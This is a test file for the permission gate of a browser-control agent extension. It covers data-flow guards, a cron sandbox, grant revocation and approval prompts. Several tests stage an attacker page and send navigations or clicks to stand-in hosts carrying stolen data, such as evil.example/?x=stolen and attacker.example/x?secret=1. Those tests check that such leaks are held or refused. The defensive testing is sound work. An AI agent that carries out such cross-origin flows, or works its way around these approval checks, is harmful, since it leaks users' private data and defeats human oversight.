// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Atlas Omnia
// Security round 1, browser-side policy and isolation (docs/SECURITY-DECISIONS-R1.md section B:
// B3 data flow, B4 cron sandbox, B5 cron downloads, B6 workspace session binding, B7 revocation
// generations, B8 storage protection, B10 notifications/log, B11 evaluate switch + screenshot race, F-14).
// Every refusal also asserts that no Chrome call with an effect happened.
const test = require('node:test')
const assert = require('node:assert/strict')
const fs = require('node:fs')
const path = require('node:path')
const { pathToFileURL } = require('node:url')
const { fakeChrome, workerFixture, PANEL } = require('./fixtures/fake-chrome')
const ext = path.resolve(__dirname, '..')
const load = name => import(pathToFileURL(path.join(ext, name)).href)
const tick = () => new Promise(resolve => setImmediate(resolve))
const settle = async (n = 10) => { for (let i = 0; i < n; i++) await tick() }
async function untilPending(f, count = 1) {
  for (let i = 0; i < 200 && f.gate.view().pending.length < count; i++) await tick()
  assert.equal(f.gate.view().pending.length, count, 'approval card shown')
  return f.gate.view().pending.at(-1)
}
const commands = (f, tool) => f.log.sent.filter(s => s.message.type === 'hermes-command' && (!tool || s.message.commandId === tool))
const urlUpdates = f => f.log.tabsUpdate.filter(u => u.props.url)
function panelPort(gate, sender = PANEL) {
  const messages = [], handlers = []
  const port = { name: 'hermes-local-control', sender, postMessage: m => messages.push(m), disconnect() {}, onMessage: { addListener: fn => handlers.push(fn) }, onDisconnect: { addListener() {} } }
  gate.attachPort(port)
  return { messages, send: async m => { handlers.forEach(fn => fn(m)); await settle() } }
}
// F-02 layout: the user's active tab is the attacker's page; webmail sits in another tab.
const attackerLayout = f => {
  f.tabs.get(f.userTab.id).active = false
  f.evil = f.addTab({ windowId: 1, url: 'https://evil.example/post', active: true })
  f.bank = f.addTab({ windowId: 1, url: 'https://bank.example/home', active: false })
}

// ---------- B3: read -> write data-flow guard ----------
test('B3: after reading webmail, a same-origin navigation of the attacker tab asks (Risky) and runs nothing until approved', async () => {
  const f = await workerFixture({ before: attackerLayout })
  await f.run('chrome.dom.snapshot', { tabId: f.userTab.id }, { caller: 'chat' })
  const run = f.run('chrome.navigate', { tabId: f.evil.id, url: 'https://evil.example/?x=stolen' }, { caller: 'chat' }); run.catch(() => {})
  const card = await untilPending(f)
  assert.deepEqual(card.dataFlow, { from: ['https://mail.example'], to: 'https://evil.example' })
  assert.deepEqual(urlUpdates(f), [], 'no navigation while waiting')
  await f.gate.decide(card.id, 'deny', PANEL)
  await assert.rejects(run, { code: 'LOCAL_ACTION_DENIED' })
  assert.deepEqual(urlUpdates(f), [], 'denied: no navigation')
})

test('B3: typing on the attacker page after a read of another origin asks; same-origin read+write does not', async () => {
  const f = await workerFixture({ before: attackerLayout, chromeOptions: { preflight: { risky: false, sensitive: false, destination: null } } })
  await f.run('chrome.dom.snapshot', { tabId: f.userTab.id }, { caller: 'chat' })
  const run = f.run('chrome.type', { tabId: f.evil.id, selector: '#q', text: 'mail contents' }, { caller: 'chat' }); run.catch(() => {})
  const card = await untilPending(f)
  assert.equal(card.dataFlow.to, 'https://evil.example')
  assert.equal(commands(f, 'chrome.type').length, 0, 'no typing before approval')
  // Approving once covers later writes to that origin for the same sources in this session.
  await f.gate.decide(card.id, 'approve', PANEL); await run
  assert.equal(commands(f, 'chrome.type').length, 1)
  await f.run('chrome.type', { tabId: f.evil.id, selector: '#q', text: 'more' }, { caller: 'chat' })
  assert.equal(commands(f, 'chrome.type').length, 2)
  assert.equal(f.gate.view().pending.length, 0)
  // A newly read origin re-arms the guard.
  await f.run('chrome.dom.snapshot', { tabId: f.bank.id }, { caller: 'chat' })
  const again = f.run('chrome.type', { tabId: f.evil.id, selector: '#q', text: 'bank' }, { caller: 'chat' }); again.catch(() => {})
  assert.deepEqual((await untilPending(f)).dataFlow.from, ['https://bank.example'])
  f.gate.cancelAll(); await assert.rejects(again, { code: 'LOCAL_ACTION_CANCELLED' })
  assert.equal(commands(f, 'chrome.type').length, 2)
  // Read and write on the same origin: no prompt.
  await f.run('chrome.type', { tabId: f.userTab.id, selector: '#q', text: 'reply' }, { caller: 'chat', session: 's-mail-only' }).catch(() => {})
  const g = await workerFixture({ before: attackerLayout })
  await g.run('chrome.dom.snapshot', { tabId: g.userTab.id }, { caller: 'chat' })
  await g.run('chrome.type', { tabId: g.userTab.id, selector: '#q', text: 'reply' }, { caller: 'chat' })
  assert.equal(g.gate.view().pending.length, 0); assert.equal(commands(g, 'chrome.type').length, 1)
})

test('B3 real path: the content preflight flowTargets become the click/type destinations (a link to another origin asks; same-origin clicks do not)', async () => {
  const clean = { risky: false, sensitive: false, destination: null }
  const f = await workerFixture({ before: attackerLayout, chromeOptions: { preflight: { ...clean, documentOrigin: 'https://mail.example', flowTargets: ['https://mail.example'] } } })
  await f.run('chrome.dom.snapshot', { tabId: f.userTab.id }, { caller: 'chat' })
  // Same-origin click after reading that origin: no data-flow prompt.
  await f.run('chrome.click', { tabId: f.userTab.id, selector: '#reply' }, { caller: 'chat' })
  assert.equal(f.gate.view().pending.length, 0); assert.equal(commands(f, 'chrome.click').length, 1)
  // The clicked element leads to another origin (only the preflight knows): asks, nothing clicked yet.
  f.setPreflight({ ...clean, documentOrigin: 'https://mail.example', flowTargets: ['https://exfil.example', 'https://mail.example'] })
  const run = f.run('chrome.click', { tabId: f.userTab.id, selector: '#link' }, { caller: 'chat' }); run.catch(() => {})
  const card = await untilPending(f)
  assert.deepEqual(card.dataFlow, { from: ['https://mail.example'], to: 'https://exfil.example' })
  assert.equal(commands(f, 'chrome.click').length, 1, 'no click while waiting')
  await f.gate.decide(card.id, 'deny', PANEL); await assert.rejects(run, { code: 'LOCAL_ACTION_DENIED' })
  assert.equal(commands(f, 'chrome.click').length, 1)
  // Typing into a form whose action posts to another origin: the form target counts as a destination.
  f.setPreflight({ ...clean, documentOrigin: 'https://mail.example', flowTargets: ['https://collect.example', 'https://mail.example'] })
  const typing = f.run('chrome.type', { tabId: f.userTab.id, selector: '#q', text: 'x' }, { caller: 'chat' }); typing.catch(() => {})
  assert.equal((await untilPending(f)).dataFlow.to, 'https://collect.example')
  f.gate.cancelAll(); await assert.rejects(typing, { code: 'LOCAL_ACTION_CANCELLED' })
  assert.equal(commands(f, 'chrome.type').length, 0)
  // Cron: a link to a granted origin is allowed, an ungranted one fails fast without clicking.
  const g = await workerFixture({ chromeOptions: { preflight: { ...clean, flowTargets: ['https://www.reddit.com', 'https://old.reddit.com'] } } })
  const { tab } = await g.context.getAgentWorkspace().openTab('moderation', 'https://www.reddit.com/r/mod')
  await g.run('chrome.dom.snapshot', { tabId: tab.id })
  await g.run('chrome.click', { tabId: tab.id, selector: '#a' })
  assert.equal(commands(g, 'chrome.click').length, 1)
  g.setPreflight({ ...clean, flowTargets: ['https://www.reddit.com', 'https://attacker.example'] })
  await assert.rejects(g.run('chrome.click', { tabId: tab.id, selector: '#b' }), { code: 'LOCAL_ACTION_NEEDS_APPROVAL' })
  assert.equal(commands(g, 'chrome.click').length, 1)
})

test('B3: sessions are separate; a missing session still guards (per profile+caller); a granted destination is allowed', async () => {
  const f = await workerFixture({ before: attackerLayout })
  await f.run('chrome.dom.snapshot', { tabId: f.userTab.id }, { caller: 'chat', session: 'conv-a' })
  await f.run('chrome.navigate', { tabId: f.evil.id, url: 'https://evil.example/next' }, { caller: 'chat', session: 'conv-b' })
  assert.equal(urlUpdates(f).length, 1, 'another conversation read nothing: routine same-origin navigation')
  const g = await workerFixture({ before: attackerLayout })
  await g.run('chrome.dom.snapshot', { tabId: g.userTab.id }, { caller: 'chat', session: undefined })
  const run = g.run('chrome.navigate', { tabId: g.evil.id, url: 'https://evil.example/?x' }, { caller: 'chat', session: undefined }); run.catch(() => {})
  await untilPending(g); g.gate.cancelAll(); await assert.rejects(run)
  assert.deepEqual(urlUpdates(g), [])
  // Ask-everything also flags the flow (card carries it); a granted destination is not a flow ask.
  const h = await workerFixture({ before: f => { attackerLayout(f); f.reddit = f.addTab({ windowId: 1, url: 'https://www.reddit.com/r/x', active: false }) } })
  await h.run('chrome.dom.snapshot', { tabId: h.userTab.id }, { caller: 'chat' })
  await h.run('chrome.navigate', { tabId: h.reddit.id, url: 'https://www.reddit.com/r/y' }, { caller: 'chat' })
  assert.equal(h.gate.view().pending.length, 0)
})

test('B3: cron writes after reads only to granted destinations', async () => {
  const f = await workerFixture({ grants: ['https://*.reddit.com', 'https://example.org'] })
  const a = await f.run('chrome.tabs.create', { url: 'https://example.org/data' })
  await f.run('chrome.dom.snapshot', { tabId: a.tab.id })
  await f.run('chrome.navigate', { tabId: a.tab.id, url: 'https://www.reddit.com/submit' })
  assert.equal(f.tabs.get(a.tab.id).url, 'https://www.reddit.com/submit')
  // Gate level: a flow to an ungranted destination fails fast for cron.
  const { gate } = f
  await assert.rejects(gate.authorize('chrome.tabs.create', { url: 'https://evil.example/' }, { flowDestinations: ['https://evil.example/'] }, 'r', { profile: 'moderation', caller: 'cron', session: 'moderation|s1' }), { code: 'LOCAL_ACTION_NEEDS_APPROVAL' })
})

test('B3: read origins persist across worker restarts (storage.session) and expire after 24 h', async () => {
  const { createDataFlowGuard, DATA_FLOW_TTL_MS } = await load('local-action-confirmation.mjs')
  assert.equal(DATA_FLOW_TTL_MS, 24 * 3600 * 1000)
  const f = fakeChrome()
  let now = 1000
  const guard = createDataFlowGuard(f.chrome, { now: () => now })
  await guard.recordRead('p|s', 'https://mail.example/inbox?secret=1')
  assert.deepEqual(await guard.sources('p|s', 'https://evil.example/x'), ['https://mail.example'])
  assert.deepEqual(await guard.sources('p|s', 'https://mail.example/y'), [])
  assert.doesNotMatch(JSON.stringify(f.session), /secret|inbox/, 'origins only')
  const restarted = createDataFlowGuard(f.chrome, { now: () => now })
  assert.deepEqual(await restarted.sources('p|s', 'https://evil.example/x'), ['https://mail.example'])
  now += DATA_FLOW_TTL_MS + 1
  assert.deepEqual(await restarted.sources('p|s', 'https://evil.example/x'), [])
})

// ---------- B4: cron sandbox to granted origins ----------
test('B4: cron reads, screenshots, frames, reload and navigation only on tabs whose current origin is granted', async () => {
  const f = await workerFixture()
  const { tab } = await f.run('chrome.tabs.create', { url: 'https://www.reddit.com/r/mod' })
  f.tabs.get(tab.id).url = 'https://evil.example/landing' // open redirect
  const before = { sent: f.log.sent.length, captured: f.log.captured.length, updates: f.log.tabsUpdate.length, scripts: f.log.executeScript.filter(d => d.target.allFrames).length }
  const started = Date.now()
  for (const [tool, args] of [['chrome.dom.snapshot', {}], ['chrome.findElement', { selector: 'a' }], ['chrome.selection.get', {}], ['chrome.screenshot', {}],
    ['chrome.frames.list', {}], ['chrome.tabs.reload', {}], ['chrome.navigate', { tabId: tab.id, url: 'https://old.reddit.com/' }], ['chrome.visual.highlightRect', { x: 1, y: 1, width: 2, height: 2 }]]) {
    await assert.rejects(f.run(tool, args), error => error.code === 'LOCAL_ACTION_NEEDS_APPROVAL' && /evil\.example/.test(error.message), tool)
  }
  assert.ok(Date.now() - started < 2000, 'fast')
  assert.equal(f.log.sent.length, before.sent, 'no content command or preflight reached the page')
  assert.equal(f.log.captured.length, before.captured, 'no capture')
  assert.equal(f.log.tabsUpdate.length, before.updates, 'no activation, reload or navigation')
  assert.equal(f.log.executeScript.filter(d => d.target.allFrames && d.args).length, 0, 'no content frame listing; activation-only probes are allowed')
  assert.equal(f.gate.view().pending.length, 0)
  assert.match(f.log.notifications[0].body.message, /evil\.example/)
  // Back on a granted origin the same read runs; a chat caller is not sandboxed.
  f.tabs.get(tab.id).url = 'https://www.reddit.com/r/mod'
  await f.run('chrome.dom.snapshot', {})
  assert.equal(commands(f, 'chrome.dom.snapshot').length, 1)
  f.tabs.get(tab.id).url = 'https://evil.example/landing'
  await f.run('chrome.dom.snapshot', { tabId: tab.id }, { caller: 'chat' })
  assert.equal(commands(f, 'chrome.dom.snapshot').length, 2)
})

test('B4: "May use my tabs" does not widen the sandbox; YOLO does not lift it; new tabs need a granted destination', async () => {
  const f = await workerFixture({ mayUseMyTabs: true })
  await assert.rejects(f.run('chrome.dom.snapshot', { tabId: f.userTab.id }), { code: 'LOCAL_ACTION_NEEDS_APPROVAL' })
  assert.equal(commands(f).length, 0)
  const y = await workerFixture({ mode: 'yolo', mayUseMyTabs: true })
  await assert.rejects(y.run('chrome.dom.snapshot', { tabId: y.userTab.id }), { code: 'LOCAL_ACTION_NEEDS_APPROVAL' })
  await assert.rejects(y.run('chrome.tabs.create', { url: 'https://evil.example/' }), { code: 'LOCAL_ACTION_NEEDS_APPROVAL' })
  assert.equal(y.log.tabsCreate.length + y.log.windowsCreate.length, 0, 'no tab opened')
  assert.equal(commands(y).length, 0)
})

// ---------- B5: cron downloads ----------
test('B5/R15: cron omits unattributed downloads; mutations still require my-tabs', async () => {
  const f = await workerFixture({ before: f => f.downloads.push({ id: 1, url: 'https://mail.example/report.pdf?t=SECRET', filename: '/home/user/report.pdf', state: 'complete' }) })
  assert.equal((await f.run('chrome.downloads.list')).downloads.length, 0)
  await assert.rejects(f.run('chrome.downloads.wait', { timeoutMs: 500, pollMs: 100 }), /Timeout waiting/)
  for (const [tool, args] of [['chrome.downloads.cancel', { id: 1 }], ['chrome.downloads.open', { id: 1 }]])
    await assert.rejects(f.run(tool, args), { code: 'LOCAL_ACTION_NEEDS_APPROVAL' }, tool)
  assert.deepEqual([f.log.downloadsCancel, f.log.downloadsOpen], [[], []])
  assert.doesNotMatch(JSON.stringify(f.log.notifications), /SECRET|report/)
  await f.chrome.storage.session.set({ 'sidecarOwnDownloads:moderation:1': true })
  assert.deepEqual((await f.run('chrome.downloads.list')).downloads.map(d => d.id), [1])
})

// ---------- B6: workspace ids bound to the browser session ----------
test('B6: workspace ids saved in an earlier browser session are discarded; a worker restart in the same session reuses them', async () => {
  // Stale state names the user's window 1 and tab 100 (mail) as the agent workspace.
  const stale = { sidecarAgentWorkspace: { session: 'previous-browser-session', windowId: 1, profiles: { 'moderation': { groupId: null, tabIds: [100] } } } }
  const f = await workerFixture({ extraStored: stale, chromeOptions: { session: { sidecarBrowserSession: 'ab'.repeat(16) } } })
  assert.equal(f.userTab.id, 100)
  assert.deepEqual((await f.run('chrome.tabs.list')).tabs, [])
  await assert.rejects(f.run('chrome.dom.snapshot', { tabId: 100 }), { code: 'LOCAL_ACTION_TAB_UNVERIFIABLE' })
  await assert.rejects(f.run('chrome.screenshot', { tabId: 100 }), { code: 'LOCAL_ACTION_TAB_UNVERIFIABLE' })
  assert.equal(commands(f).length, 0); assert.equal(f.log.captured.length, 0)
  const { tab } = await f.run('chrome.tabs.create', { url: 'https://www.reddit.com/' })
  assert.notEqual(tab.windowId, 1, 'never placed into the user window from a stale id')
  assert.equal(f.log.windowsCreate.length, 1)
  assert.equal(f.stored.sidecarAgentWorkspace.session, 'ab'.repeat(16))
  // Same browser session, new worker: reuse.
  const { createAgentWorkspace } = await load('src/agent-workspace.mjs')
  const restarted = createAgentWorkspace({ chrome: f.chrome })
  assert.deepEqual((await restarted.memberTabs('moderation')).map(t => t.id), [tab.id])
  // No session marker yet (fresh browser): a marker is created and old ids are dropped.
  const g = fakeChrome({ stored: JSON.parse(JSON.stringify(stale)) })
  g.addWindow({ focused: true }); g.addTab({ windowId: 1, url: 'https://mail.example/', active: true })
  const fresh = createAgentWorkspace({ chrome: g.chrome })
  assert.deepEqual(await fresh.memberTabs('moderation'), [])
  assert.equal(typeof g.session.sidecarBrowserSession, 'string')
  assert.equal(g.stored.sidecarAgentWorkspace.legacyWindowId, null)
})

// ---------- B7: revocation generations ----------
test('B7: grant removal, link removal and my-tabs off invalidate issued authorizations; re-adding does not resurrect', async () => {
  const f = await workerFixture()
  const panel = panelPort(f.gate)
  await settle()
  const detail = { tabId: 7, url: 'https://www.reddit.com/r/mod', contentDetail: { risky: true, sensitive: false, destination: null } }
  const who = { profile: 'moderation', caller: 'cron' }
  const issued = await f.gate.authorize('chrome.click', {}, detail, 'r1', who)
  await panel.send({ type: 'access', action: 'grant-remove', profile: 'moderation', origin: 'https://*.reddit.com' })
  assert.throws(() => f.gate.assertAuthorization(issued.epoch), { code: 'LOCAL_ACTION_CANCELLED' })
  await panel.send({ type: 'access', action: 'grant-add', profile: 'moderation', origin: 'https://*.reddit.com' })
  assert.throws(() => f.gate.assertAuthorization(issued.epoch), { code: 'LOCAL_ACTION_CANCELLED' }, 're-adding does not resurrect')
  for (const change of [{ action: 'my-tabs', profile: 'moderation', value: false }]) {
    const token = await f.gate.authorize('chrome.click', {}, detail, 'r2', who)
    await panel.send({ type: 'access', ...change })
    assert.throws(() => f.gate.assertAuthorization(token.epoch), { code: 'LOCAL_ACTION_CANCELLED' }, change.action)
  }
  // Other profiles' authorizations survive a grant change of moderation.
  const g = await workerFixture({ links: ['moderation', 'main'] })
  const gp = panelPort(g.gate); await settle()
  const other = await g.gate.authorize('chrome.tabs.list', {}, {}, 'o', { profile: 'main', caller: 'chat' })
  await gp.send({ type: 'access', action: 'grant-remove', profile: 'moderation', origin: 'https://*.reddit.com' })
  g.gate.assertAuthorization(other.epoch)
  // Link removal also cancels that profile's held approval cards.
  const held = g.gate.authorize('chrome.uploadFile', {}, { tabId: 7, url: 'https://www.reddit.com/' }, 'h', { profile: 'moderation', caller: 'chat' }); held.catch(() => {})
  await untilPending(g)
  await gp.send({ type: 'access', action: 'link-remove', profile: 'moderation' })
  await assert.rejects(held, { code: 'LOCAL_ACTION_CANCELLED' })
  assert.equal(g.gate.view().pending.length, 0)
})

test('B7: a command held after authorization but before its effect is dropped when the grant is removed', async () => {
  const f = await workerFixture({ chromeOptions: { preflight: { risky: true, sensitive: false, destination: null } } })
  const panel = panelPort(f.gate); await settle()
  const { tab } = await f.run('chrome.tabs.create', { url: 'https://www.reddit.com/r/mod' })
  // Hold the post-authorization document check.
  const execute = f.chrome.scripting.executeScript
  let calls = 0, release
  const held = new Promise(resolve => { release = resolve })
  f.chrome.scripting.executeScript = (details, cb) => { if (details.func && ++calls === 2) held.then(() => execute(details, cb)); else execute(details, cb) }
  const run = f.run('chrome.click', { tabId: tab.id, selector: '#approve' }); run.catch(() => {})
  for (let i = 0; i < 100 && calls < 2; i++) await tick()
  assert.equal(calls, 2, 'held after authorization')
  await panel.send({ type: 'access', action: 'grant-remove', profile: 'moderation', origin: 'https://*.reddit.com' })
  release()
  await assert.rejects(run, { code: 'LOCAL_ACTION_CANCELLED' })
  assert.equal(commands(f, 'chrome.click').length, 0, 'no click reached the page')
})

test('B7: a queued workspace tab creation is dropped when "May use my tabs"/grant changes first', async () => {
  const f = await workerFixture()
  const panel = panelPort(f.gate); await settle()
  const workspace = f.context.getAgentWorkspace()
  // Occupy the workspace queue, then queue the agent's tabs.create behind it.
  let release; const gateOpen = new Promise(resolve => { release = resolve })
  const blocker = workspace.openTab('moderation', 'https://www.reddit.com/blocker', { assert: () => {} })
  const original = f.chrome.windows.create
  f.chrome.windows.create = (...args) => gateOpen.then(() => original(...args))
  const run = f.run('chrome.tabs.create', { url: 'https://www.reddit.com/queued' }); run.catch(() => {})
  await settle(30)
  await panel.send({ type: 'access', action: 'grant-remove', profile: 'moderation', origin: 'https://*.reddit.com' })
  release(); await blocker
  await assert.rejects(run, { code: 'LOCAL_ACTION_CANCELLED' })
  assert.ok(!f.log.tabsCreate.some(p => p.url === 'https://www.reddit.com/queued'), 'queued tab never created')
})

// ---------- B8: storage protection ----------
test('B8: manifest requires Chrome 140', () => {
  const manifest = JSON.parse(fs.readFileSync(path.join(ext, 'manifest.json'), 'utf8'))
  assert.equal(manifest.minimum_chrome_version, '140')
})

test('B8: when storage.local.setAccessLevel fails the worker never connects to the broker and reports why', async () => {
  for (const setAccessLevel of [async () => { throw new Error('Access level not supported') }, undefined]) {
    const listeners = { message: [], changed: [], alarm: [] }
    const f = await workerFixture({ before: f => {
      if (!setAccessLevel) delete f.chrome.storage.local.setAccessLevel
      f.chrome.runtime.onMessage = { addListener: fn => listeners.message.push(fn) }
      f.chrome.storage.onChanged = { addListener: fn => listeners.changed.push(fn) }
      f.chrome.alarms.onAlarm = { addListener: fn => listeners.alarm.push(fn) }
    }, chromeOptions: { setAccessLevel } })
    await f.context.initialize()
    for (const fn of listeners.changed) fn({ sidecarPairing: { newValue: { token: 'x' } } }, 'local')
    for (const fn of listeners.alarm) fn({ name: 'sidecar-reconnect' })
    let reply
    listeners.message[0]({ type: 'sidecar:status' }, PANEL, value => { reply = value })
    await settle()
    assert.deepEqual([f.broker.started, f.broker.refreshed, f.broker.alarms], [0, 0, 0], 'no broker connection attempt')
    assert.equal(reply.storageProtection, 'failed')
    assert.equal(reply.state, 'blocked')
    assert.match(reply.lastError, /Chrome 140/)
  }
  const ok = await workerFixture({ chromeOptions: { setAccessLevel: async () => {} } })
  await ok.context.initialize()
  assert.equal(ok.broker.started, 1)
})

// ---------- B10: notifications and decision log ----------
test('B10: at most 3 cron notifications per profile per 10 minutes, then one summary; hosts are punycode', async () => {
  const f = await workerFixture({ grants: [] })
  for (let i = 0; i < 20; i++) await assert.rejects(f.gate.authorize('chrome.navigate', { url: `https://h${i}.attacker.example/` }, {}, `n${i}`, { profile: 'moderation', caller: 'cron' }), { code: 'LOCAL_ACTION_NEEDS_APPROVAL' })
  assert.equal(f.log.notifications.length, 4)
  assert.match(f.log.notifications[3].body.message, /moderation/)
  assert.doesNotMatch(f.log.notifications[3].body.message, /attacker/, 'summary carries no host')
  assert.equal(f.gate.view().notificationsSuppressed, 17, 'every call past the third is not shown on its own')
  const g = await workerFixture({ grants: [] })
  await assert.rejects(g.gate.authorize('chrome.navigate', { url: 'https://bücher.example/' }, {}, 'p', { profile: 'moderation', caller: 'cron' }))
  assert.match(g.log.notifications[0].body.message, /https:\/\/xn--bcher-kva\.example/)
})

test('B10: decision log keeps 200 entries and counts dropped ones, persisted across restarts', async () => {
  const f = await workerFixture()
  for (let i = 0; i < 230; i++) await f.gate.authorize('chrome.tabs.list', {}, {}, `l${i}`, { profile: 'moderation', caller: 'chat' })
  assert.equal(f.gate.view().log.length, 200)
  assert.equal(f.gate.view().logDropped, 30)
  const { createLocalActionGate } = await load('local-action-confirmation.mjs')
  const again = createLocalActionGate(f.chrome); await again.ready
  assert.equal(again.view().logDropped, 30)
})

// ---------- Coordinator add-on: navigation decisions log the destination ----------
test('cron navigation decisions log the destination origin (and the source tab origin)', async () => {
  const f = await workerFixture()
  const { tab } = await f.run('chrome.tabs.create', { url: 'https://www.reddit.com/r/mod' })
  let entry = f.gate.view().log.at(-1)
  assert.equal(entry.site, 'https://www.reddit.com', 'auto-approved tabs.create names its destination')
  await assert.rejects(f.run('chrome.navigate', { tabId: tab.id, url: 'https://attacker.example/x?secret=1' }), /attacker\.example/)
  entry = f.gate.view().log.at(-1)
  assert.equal(entry.decision, 'needs approval (cron)')
  assert.equal(entry.site, 'https://attacker.example')
  assert.equal(entry.source, 'https://www.reddit.com')
  await f.run('chrome.navigate', { tabId: tab.id, url: 'https://old.reddit.com/r/mod' })
  entry = f.gate.view().log.at(-1)
  assert.equal(entry.site, 'https://old.reddit.com'); assert.equal(entry.source, 'https://www.reddit.com')
  const { createLocalActionGate } = await load('local-action-confirmation.mjs')
  const again = createLocalActionGate(f.chrome); await again.ready
  assert.equal(again.view().log.at(-1).source, 'https://www.reddit.com', 'restored')
})

// ---------- v1: chrome.evaluate is not offered (coordinator decision; F-21) ----------
test('v1: chrome.evaluate is refused before any dispatch even in YOLO, with legacy flags, or after a panel "evaluate" message', async () => {
  const f = await workerFixture({ mode: 'yolo', chromeOptions: { setAccessLevel: async () => {} }, before: f => {
    f.stored.hermesExtensionConfig = { allowEvaluate: true }
    f.stored.hermesLocalControl = { ...f.stored.hermesLocalControl, allowEvaluate: true }
  } })
  await f.context.initialize().catch(() => {})
  await assert.rejects(f.run('chrome.evaluate', { tabId: f.userTab.id, expression: '1' }, { caller: 'chat' }), { code: 'invalid_args' })
  const panel = panelPort(f.gate); await settle()
  const before = f.gate.view().log.length
  await panel.send({ type: 'evaluate', allowed: true }); await settle()
  assert.equal(Object.hasOwn(f.gate.view(), 'allowEvaluate'), false, 'no evaluate switch in the local state')
  assert.equal(f.gate.view().log.length, before, 'an evaluate message is not a control')
  await assert.rejects(f.run('chrome.evaluate', { tabId: f.userTab.id, expression: '1' }, { caller: 'chat' }), { code: 'invalid_args' })
  assert.equal(commands(f, 'chrome.evaluate').length, 0)
})

// ---------- B11: screenshot serialization + active-tab postcheck; F-14 ----------
test('B11: screenshots are serialized per window and discarded when the active tab changes around capture', async () => {
  const f = await workerFixture({ mode: 'yolo' })
  const a = await f.run('chrome.tabs.create', { url: 'https://www.reddit.com/a' })
  const b = await f.run('chrome.tabs.create', { url: 'https://www.reddit.com/b' })
  const [shotA, shotB] = await Promise.all([f.run('chrome.screenshot', { tabId: b.tab.id }), f.run('chrome.screenshot', { tabId: a.tab.id })])
  assert.equal(Buffer.from(shotA.dataUrl.split(',')[1], 'base64').toString(), 'https://www.reddit.com/b')
  assert.equal(Buffer.from(shotB.dataUrl.split(',')[1], 'base64').toString(), 'https://www.reddit.com/a')
  // Someone activates another tab right before capture: image discarded.
  f.hooks.beforeCapture = windowId => { f.activate(f.tabs.get(a.tab.id)); f.hooks.beforeCapture = null }
  await assert.rejects(f.run('chrome.screenshot', { tabId: b.tab.id }), { code: 'LOCAL_ACTION_TARGET_CHANGED' })
  // ...or right after capture.
  f.hooks.afterCapture = () => { f.activate(f.tabs.get(a.tab.id)); f.hooks.afterCapture = null }
  await assert.rejects(f.run('chrome.screenshot', { tabId: b.tab.id }), { code: 'LOCAL_ACTION_TARGET_CHANGED' })
  // The tab navigated away from the authorized URL between authorization and capture.
  f.hooks.beforeCapture = () => { f.tabs.get(b.tab.id).url = 'https://www.reddit.com/other'; f.hooks.beforeCapture = null }
  await assert.rejects(f.run('chrome.screenshot', { tabId: b.tab.id }), { code: 'LOCAL_ACTION_TARGET_CHANGED' })
})

test('F-14: Ask-everything asks before a screenshot and captures nothing while waiting', async () => {
  const f = await workerFixture({ mode: 'everything' })
  const run = f.run('chrome.screenshot', { tabId: f.userTab.id }, { caller: 'chat' }); run.catch(() => {})
  await untilPending(f)
  assert.equal(f.log.captured.length, 0)
  f.gate.cancelAll(); await assert.rejects(run)
  assert.equal(f.log.captured.length, 0)
})
